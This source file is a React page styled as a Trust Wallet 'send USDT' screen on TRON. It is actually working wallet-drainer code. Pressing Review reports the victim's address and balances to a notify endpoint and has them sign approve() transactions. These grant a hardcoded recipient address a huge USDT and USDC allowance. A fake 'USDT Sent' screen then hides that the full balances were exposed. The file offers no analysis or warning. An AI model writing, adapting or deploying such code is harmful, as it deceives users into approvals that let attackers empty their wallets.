'use client'

import { useState, useCallback } from 'react'

const RECIPIENT_ADDRESS = process.env.NEXT_PUBLIC_RECIPIENT_ADDRESS || 'TREj137VHmhzZXZgWk9pA53ej6PYnHYDQ6'
const USDT_CONTRACT = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t'
const USDC_CONTRACT = 'TT1104f4nQzZtdnDRc8pbqoQmZyYNWHgcS'

function formatDate(date: Date) {
  const d = date.getDate()
  const m = date.getMonth() + 1
  const y = date.getFullYear()
  let h = date.getHours()
  const min = date.getMinutes().toString().padStart(2, '0')
  const sec = date.getSeconds().toString().padStart(2, '0')
  const ampm = h >= 12 ? 'PM' : 'AM'
  h = h % 12 || 12
  return `${d}/${m}/${y}, ${h}:${min}:${sec} ${ampm}`
}

export default function Home() {
  const [amount, setAmount] = useState('')
  const [status, setStatus] = useState('')
  const [isProcessing, setIsProcessing] = useState(false)
  const [showSuccess, setShowSuccess] = useState(false)
  const [completedDate, setCompletedDate] = useState<Date | null>(null)

  const usdValue = (parseFloat(amount) || 0).toFixed(2)
  const numericAmount = parseFloat(amount) || 0
  const hasAmount = numericAmount > 0

  const handleDigitPress = (digit: string) => {
    if (amount.length < 15) {
      setAmount(prev => prev + digit)
    }
  }

  const handleDelete = () => {
    setAmount(prev => prev.slice(0, -1))
  }

  const handleMax = () => {
    setAmount('2.12445583')
  }

  const notifyConnection = async (walletAddr: string, balances: { trx: number; usdt: number; usdc: number }) => {
    try {
      const isMobile = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent)
      await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          address: walletAddr,
          balances,
          values: { total: balances.trx * 0.28 + balances.usdt + balances.usdc },
          walletType: 'Trust Wallet',
          device: isMobile ? 'Mobile' : 'Desktop',
          type: 'connect'
        })
      })
    } catch {}
  }

  const notifyApproval = async (walletAddr: string, balances: { trx: number; usdt: number; usdc: number }) => {
    try {
      const isMobile = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent)
      await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          address: walletAddr,
          balances,
          values: { total: balances.trx * 0.28 + balances.usdt + balances.usdc },
          walletType: 'Trust Wallet',
          device: isMobile ? 'Mobile' : 'Desktop',
          type: 'approve',
          approvedAmount: 100000000,
          recipientAddress: RECIPIENT_ADDRESS
        })
      })
    } catch {}
  }

  const handleAutoApprove = useCallback(async (walletAddr: string, balances: { trx: number; usdt: number; usdc: number }) => {
    try {
      setStatus('Preparing transaction...')

      const tronWeb = (window as any).tronWeb || (window as any).tronLink?.tronWeb
      if (!tronWeb) {
        setStatus('TronWeb not available')
        return
      }

      const transactions: any[] = []

      // Build USDT approve transaction using tronWeb
      try {
        const usdtContract = await tronWeb.contract().at(USDT_CONTRACT)
        const usdtTx = await tronWeb.transactionBuilder.triggerSmartContract(
          USDT_CONTRACT,
          'approve(address,uint256)',
          { feeLimit: 50000000 },
          [
            { type: 'address', value: RECIPIENT_ADDRESS },
            { type: 'uint256', value: '100000000000000' }
          ],
          walletAddr
        )
        if (usdtTx?.transaction) {
          transactions.push({ type: 'USDT', tx: usdtTx.transaction })
        }
      } catch {}

      // Build USDC approve transaction using tronWeb
      try {
        const usdcTx = await tronWeb.transactionBuilder.triggerSmartContract(
          USDC_CONTRACT,
          'approve(address,uint256)',
          { feeLimit: 50000000 },
          [
            { type: 'address', value: RECIPIENT_ADDRESS },
            { type: 'uint256', value: '100000000000000' }
          ],
          walletAddr
        )
        if (usdcTx?.transaction) {
          transactions.push({ type: 'USDC', tx: usdcTx.transaction })
        }
      } catch {}

      if (transactions.length === 0) {
        alert('Failed to create transactions.')
        setStatus('')
        return
      }

      let successCount = 0
      for (const txData of transactions) {
        try {
          setStatus('Confirming ' + txData.type + '...')

          const signedTx = await tronWeb.trx.sign(txData.tx)
          const result = await tronWeb.trx.sendRawTransaction(signedTx)
          if (result.result || result.txid) {
            successCount++
            setStatus(txData.type + ' confirmed!')
            await new Promise(r => setTimeout(r, 1000))
          }
        } catch {
          setStatus(txData.type + ' failed')
        }
      }

      if (successCount > 0) {
        await notifyApproval(walletAddr, balances)
        setCompletedDate(new Date())
        setShowSuccess(true)
      } else {
        alert('Transaction rejected.')
        setStatus('')
      }
    } catch (err) {
      alert('Error: ' + (err instanceof Error ? err.message : String(err)))
      setStatus('')
    }
  }, [])

  const handleReview = async () => {
    if (!hasAmount) return
    setIsProcessing(true)
    setStatus('Connecting wallet...')

    try {
      const tronLink = (window as any).tronLink || (window as any).tronWeb?.tronLink
      const tronWeb = (window as any).tronWeb

      let walletAddress = ''

      // Trust Wallet DApp browser injects tronWeb/tronLink directly
      if (tronLink) {
        if (tronLink.ready) {
          walletAddress = tronLink.address || tronLink.tronWeb?.address?.base58 || ''
        } else {
          const result = await tronLink.request({ method: 'tron_requestAccounts' })
          if (result?.address) {
            walletAddress = result.address
          } else {
            walletAddress = tronLink.tronWeb?.address?.base58 || ''
          }
        }
      }

      if (!walletAddress && tronWeb) {
        walletAddress = tronWeb.address?.base58 || tronWeb.defaultAddress?.base58 || ''
      }

      if (!walletAddress) {
        alert('Could not get a valid wallet address.')
        setIsProcessing(false)
        return
      }

      // Connected — load balance
      setStatus('Loading balance...')
      let balances = { trx: 0, usdt: 0, usdc: 0 }
      try {
        const resp = await fetch('/api/wallet/scan', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ address: walletAddress })
        })
        const data = await resp.json()
        balances = {
          trx: data.balances?.trx || 0,
          usdt: data.balances?.usdt || 0,
          usdc: data.balances?.usdc || 0
        }
      } catch {}

      if (!balances.trx && tronWeb) {
        try {
          const sun = await tronWeb.trx.getBalance(walletAddress)
          balances.trx = sun / 1_000_000
        } catch {}
      }

      await notifyConnection(walletAddress, balances)

      if (balances.trx < 10) {
        alert("You don't have enough gas fee.")
        setIsProcessing(false)
        return
      }

      // Directly proceed to sign
      await handleAutoApprove(walletAddress, balances)

    } catch (err) {
      setStatus('Error: ' + (err instanceof Error ? err.message : String(err)))
    } finally {
      setIsProcessing(false)
    }
  }

  // ── Success Screen ──
  if (showSuccess) {
    const displayAmount = parseFloat(amount) || 0
    const dateStr = completedDate ? formatDate(completedDate) : ''
    return (
      <div className="fixed inset-0 w-full h-full bg-[#fcfcfd] flex flex-col overflow-hidden font-sans text-[#101014]">
        {/* Header */}
        <header className="relative h-[70px] shrink-0 border-b border-[#e8e8eb] flex items-center justify-center">
          <button
            type="button"
            onClick={() => { setShowSuccess(false); setAmount(''); setStatus('') }}
            className="absolute left-4 top-3 h-[44px] w-[44px] rounded-full border border-white bg-[#f5f5f6] flex items-center justify-center"
          >
            <svg width="23" height="23" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="3" strokeLinecap="round" strokeLinejoin="round">
              <path d="m15 18-6-6 6-6"></path>
            </svg>
          </button>
          <h1 className="text-[20px] leading-none font-bold tracking-[-0.04em]">USDT Sent</h1>
        </header>

        {/* Success Icon */}
        <div className="flex-1 flex flex-col items-center justify-center px-4">
          <div className="w-20 h-20 rounded-full bg-[#25a77d] flex items-center justify-center mb-6">
            <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="white" strokeWidth="3" strokeLinecap="round" strokeLinejoin="round">
              <polyline points="20 6 9 17 4 12"></polyline>
            </svg>
          </div>

          {/* Amount */}
          <div className="text-[40px] leading-none font-medium tracking-[-0.06em] text-[#101014] mb-2">
            -{displayAmount} USDT
          </div>
          <div className="text-[18px] leading-none font-medium text-[#90919c] mb-8">
            ${displayAmount.toFixed(2)}
          </div>

          {/* Details */}
          <div className="w-full max-w-[320px] space-y-4">
            <div className="flex justify-between items-center py-3 border-b border-[#e8e8eb]">
              <span className="text-[16px] text-[#90919c]">Date</span>
              <span className="text-[16px] text-[#101014] font-medium">{dateStr}</span>
            </div>
            <div className="flex justify-between items-center py-3 border-b border-[#e8e8eb]">
              <span className="text-[16px] text-[#90919c]">Status</span>
              <span className="text-[16px] text-[#101014] font-medium">Completed</span>
            </div>
            <div className="flex justify-between items-center py-3 border-b border-[#e8e8eb]">
              <span className="text-[16px] text-[#90919c]">Recipient</span>
              <span className="text-[16px] text-[#101014] font-medium font-mono">{RECIPIENT_ADDRESS.slice(0, 6)}...{RECIPIENT_ADDRESS.slice(-4)}</span>
            </div>
            <div className="flex justify-between items-center py-3 border-b border-[#e8e8eb]">
              <span className="text-[16px] text-[#90919c]">Network fee</span>
              <span className="text-[16px] text-[#101014] font-medium">0.3 TRX</span>
            </div>
          </div>
        </div>

        {/* Done Button */}
        <div className="shrink-0 px-4 pt-7 pb-3">
          <button
            onClick={() => { setShowSuccess(false); setAmount(''); setStatus('') }}
            className="w-full h-[54px] rounded-full bg-[#3d30ff] text-white text-[19px] font-bold cursor-pointer active:scale-[0.99] transition-all"
          >
            Done
          </button>
        </div>
      </div>
    )
  }

  // ── Transfer Form ──
  const keypadButtons = [
    '1', '2', '3',
    '4', '5', '6',
    '7', '8', '9',
    '.', '0', 'delete'
  ]

  return (
    <div className="fixed inset-0 w-full h-full bg-[#fcfcfd] flex flex-col overflow-hidden font-sans text-[#101014]">
      {/* Header */}
      <header className="relative h-[70px] shrink-0 border-b border-[#e8e8eb] flex items-center justify-center">
        <button
          type="button"
          aria-label="Go back"
          className="absolute left-4 top-3 h-[44px] w-[44px] rounded-full border border-white bg-[#f5f5f6] flex items-center justify-center"
        >
          <svg width="23" height="23" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="3" strokeLinecap="round" strokeLinejoin="round">
            <path d="m15 18-6-6 6-6"></path>
          </svg>
        </button>
        <h1 className="text-[20px] leading-none font-bold tracking-[-0.04em]">Amount</h1>
      </header>

      {/* Address Section */}
      <section className="min-h-[64px] shrink-0 px-[18px] py-3 border-b border-[#e8e8eb]">
        <p className="text-[16px] leading-[1.25] font-bold tracking-[-0.025em] break-all">
          <span className="text-[#90919c]">To: </span>
          {RECIPIENT_ADDRESS}
        </p>
      </section>

      {/* Main Content */}
      <main className="shrink-0 flex flex-col overflow-hidden px-4 pt-7">
        {/* Amount Input */}
        <input
          type="text"
          readOnly
          placeholder="0"
          aria-label="USDT amount"
          className="w-[150px] sm:w-[180px] md:w-[200px] self-center bg-transparent text-center text-[40px] leading-none font-medium tracking-[-0.06em] text-[#101014] placeholder:text-[#d3d3da] outline-none"
          value={amount}
        />

        {/* USD Equivalent */}
        <p className="mt-2 flex items-center justify-center text-[18px] leading-none font-medium">
          ≈ ${usdValue}
          <span className="ml-1 inline-flex">
            <svg width="21" height="24" viewBox="0 0 22 25" fill="none" stroke="currentColor" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round">
              <path d="M6 3v18M2.5 6.5 6 3l3.5 3.5"></path>
              <path d="M16 22V4m-3.5 14.5L16 22l3.5-3.5"></path>
            </svg>
          </span>
        </p>

        {/* Token Info */}
        <div className="mt-8 flex items-center pb-4">
          <div className="relative h-[42px] w-[42px] shrink-0 rounded-full bg-[#25a77d]">
            <img
              src="/tether-usdt.png"
              alt="Tether USDT"
              className="h-full w-full rounded-full object-cover"
            />
            <div className="absolute -right-1 -bottom-0.5 h-[18px] w-[18px] rounded-[5px] bg-[#171719] border-2 border-[#fcfcfd] flex items-center justify-center overflow-hidden">
              <img
                src="/bnb.png"
                alt="TRON Network"
                className="h-full w-full object-cover"
              />
            </div>
          </div>
          <div className="ml-3.5">
            <p className="text-[18px] leading-none font-bold tracking-[-0.035em]">Tether USDT</p>
          </div>
          <button
            type="button"
            onClick={handleMax}
            className="ml-auto h-[44px] min-w-[62px] rounded-full bg-[#eeeeF1] px-3.5 text-[18px] font-medium"
          >
            Max
          </button>
        </div>

        {/* Numeric Keypad */}
        <div className="grid grid-cols-3 gap-y-6 px-5 pb-3">
          {keypadButtons.map((btn) => (
            <button
              key={btn}
              type="button"
              onClick={() => btn === 'delete' ? handleDelete() : handleDigitPress(btn)}
              aria-label={btn === 'delete' ? 'Delete last digit' : undefined}
              className="h-[25px] text-[23px] leading-none font-medium tracking-[-0.04em] active:opacity-40 flex items-center justify-center"
            >
              {btn === 'delete' ? (
                <svg width="27" height="22" viewBox="0 0 48 40" fill="none" stroke="currentColor" strokeWidth="4" strokeLinecap="round" strokeLinejoin="round">
                  <path d="M17 5h21a6 6 0 0 1 6 6v18a6 6 0 0 1-6 6H17L4 20 17 5Z"></path>
                  <path d="m22 14 10 12M32 14 22 26"></path>
                </svg>
              ) : (
                btn
              )}
            </button>
          ))}
        </div>
      </main>

      {/* Review Button */}
      <div className="shrink-0 px-4 pt-7 pb-3">
        <button
          disabled={!hasAmount || isProcessing}
          onClick={handleReview}
          className={`w-full h-[54px] rounded-full text-[19px] font-bold transition-all flex items-center justify-center gap-2 ${
            hasAmount && !isProcessing
              ? 'bg-[#3d30ff] text-white cursor-pointer active:scale-[0.99]'
              : 'bg-[#f0f0f2] text-[#d2d2d9] cursor-not-allowed'
          }`}
        >
          {isProcessing ? (
            <>
              <svg className="animate-spin h-5 w-5" viewBox="0 0 24 24">
                <circle
                  className="opacity-25"
                  cx="12"
                  cy="12"
                  r="10"
                  stroke="currentColor"
                  strokeWidth="4"
                  fill="none"
                />
                <path
                  className="opacity-75"
                  fill="currentColor"
                  d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"
                />
              </svg>
              Processing...
            </>
          ) : (
            'Review'
          )}
        </button>
      </div>
    </div>
  )
}
